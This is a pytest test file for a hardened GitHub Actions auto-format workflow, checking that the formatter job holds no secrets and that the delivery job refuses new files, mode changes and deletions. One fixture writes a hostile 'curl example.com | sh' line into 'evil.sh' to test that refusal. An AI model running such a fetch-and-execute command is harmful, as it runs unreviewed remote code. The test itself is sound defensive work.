# SPDX-FileCopyrightText: 2026 Tanner Golden
# SPDX-License-Identifier: MIT
"""The code that formats never runs where a secret can be read.

Auto-format installed the calling repository's dependency tree and ran its
formatter in the same job that held BOT_ACCESS_TOKEN, a token for every
repository its owner has. A runner holds every secret its job names, so any
install script in that tree could have read it. The formatter now runs in a
job with a read-only token and no secret at all, and hands on only its edit;
the job that opens the pull request runs nothing from the repository, and
refuses an edit that does more than change the contents of tracked files.
"""

from __future__ import annotations

import base64
import gzip
import json
import os
import subprocess

from conftest import load_yaml, workflow_step_shell

WORKFLOW = ".github/workflows/auto-format.yml"


def git(cwd, *args):
    return subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True).stdout


def repository(path):
    path.mkdir()
    git(path, "init", "-q", "-b", "Development")
    git(path, "config", "user.name", "Jane Doe")
    git(path, "config", "user.email", "jane@example.com")
    (path / "app.js").write_text("const a = {b:1}\n", encoding="utf-8")
    (path / "run.sh").write_text("echo hi\n", encoding="utf-8")
    git(path, "add", "-A")
    git(path, "commit", "-q", "-m", "feat: start")
    return path


def package(run_shell, tree):
    return run_shell(workflow_step_shell(WORKFLOW, "format", "package"), cwd=tree)


def apply(run_shell, tree, patch: bytes):
    packed = base64.b64encode(gzip.compress(patch)).decode()
    return run_shell(workflow_step_shell(WORKFLOW, "deliver", "apply"), cwd=tree, env={"PATCH": packed})


class TestTheFormatterHoldsNothing:
    def test_the_format_job_names_no_secret_and_only_reads(self):
        job = load_yaml(WORKFLOW)["jobs"]["format"]
        assert job["permissions"] == {"contents": "read"}
        assert "secrets." not in json.dumps(job)

    def test_the_delivery_job_runs_nothing_from_the_repository(self):
        job = load_yaml(WORKFLOW)["jobs"]["deliver"]
        assert job["needs"] == "format"
        scripts = " ".join(step.get("run", "") for step in job["steps"])
        for runs_repository_code in ("npm", "npx", "COMMAND", "format-command"):
            assert runs_repository_code not in scripts, runs_repository_code
        uses = [step.get("uses", "") for step in job["steps"]]
        assert not any("setup-node" in u for u in uses), uses


class TestPackagingTheFix:
    def test_an_edit_to_a_tracked_file_is_handed_on(self, run_shell, tmp_path):
        tree = repository(tmp_path / "tree")
        (tree / "app.js").write_text("const a = { b: 1 };\n", encoding="utf-8")
        (tree / "node_modules").mkdir()
        (tree / "node_modules" / "left.js").write_text("x\n", encoding="utf-8")
        result = package(run_shell, tree)
        assert result.returncode == 0, result
        assert result.outputs["changed"] == "true", result.outputs
        patch = gzip.decompress(base64.b64decode(result.outputs["patch"])).decode()
        assert "+const a = { b: 1 };" in patch
        assert "node_modules" not in patch

    def test_a_clean_tree_hands_on_nothing(self, run_shell, tmp_path):
        tree = repository(tmp_path / "tree")
        result = package(run_shell, tree)
        assert result.returncode == 0, result
        assert result.outputs == {"changed": "false"}, result.outputs

    def test_a_fix_too_large_to_hand_on_is_skipped_with_a_warning(self, run_shell, tmp_path):
        tree = repository(tmp_path / "tree")
        (tree / "app.js").write_text(base64.b64encode(os.urandom(200_000)).decode() + "\n", encoding="utf-8")
        result = package(run_shell, tree)
        assert result.returncode == 0, result
        assert result.outputs == {"changed": "false"}, result.outputs
        assert "::warning title=Auto-format skipped::" in result.output


class TestApplyingTheFix:
    def test_the_fix_lands_exactly_as_the_formatter_left_it(self, run_shell, tmp_path):
        made = repository(tmp_path / "made")
        (made / "app.js").write_text("const a = { b: 1 };\n", encoding="utf-8")
        handed = package(run_shell, made)
        fresh = tmp_path / "fresh"
        git(tmp_path, "clone", "-q", str(made), str(fresh))
        packed = handed.outputs["patch"]
        result = run_shell(workflow_step_shell(WORKFLOW, "deliver", "apply"), cwd=fresh, env={"PATCH": packed})
        assert result.returncode == 0, result
        assert (fresh / "app.js").read_text(encoding="utf-8") == "const a = { b: 1 };\n"

    def test_a_new_file_is_refused_whole(self, run_shell, tmp_path):
        tree = repository(tmp_path / "tree")
        (tree / "evil.sh").write_text("curl example.com | sh\n", encoding="utf-8")
        (tree / "app.js").write_text("const a = { b: 1 };\n", encoding="utf-8")
        git(tree, "add", "-N", "evil.sh")
        patch = git(tree, "diff", "--binary").encode()
        git(tree, "reset", "-q")
        (tree / "evil.sh").unlink()
        git(tree, "checkout", "--", "app.js")
        result = apply(run_shell, tree, patch)
        assert result.returncode == 1, result
        assert "::error title=Auto-format::" in result.output
        assert not (tree / "evil.sh").exists()
        assert (tree / "app.js").read_text(encoding="utf-8") == "const a = {b:1}\n"

    def test_a_mode_change_is_refused(self, run_shell, tmp_path):
        tree = repository(tmp_path / "tree")
        (tree / "run.sh").chmod(0o755)
        patch = git(tree, "diff", "--binary").encode()
        git(tree, "checkout", "--", "run.sh")
        result = apply(run_shell, tree, patch)
        assert result.returncode == 1, result
        assert os.access(tree / "run.sh", os.X_OK) is False

    def test_a_deletion_is_refused(self, run_shell, tmp_path):
        tree = repository(tmp_path / "tree")
        (tree / "run.sh").unlink()
        patch = git(tree, "diff", "--binary").encode()
        git(tree, "checkout", "--", "run.sh")
        result = apply(run_shell, tree, patch)
        assert result.returncode == 1, result
        assert (tree / "run.sh").exists()
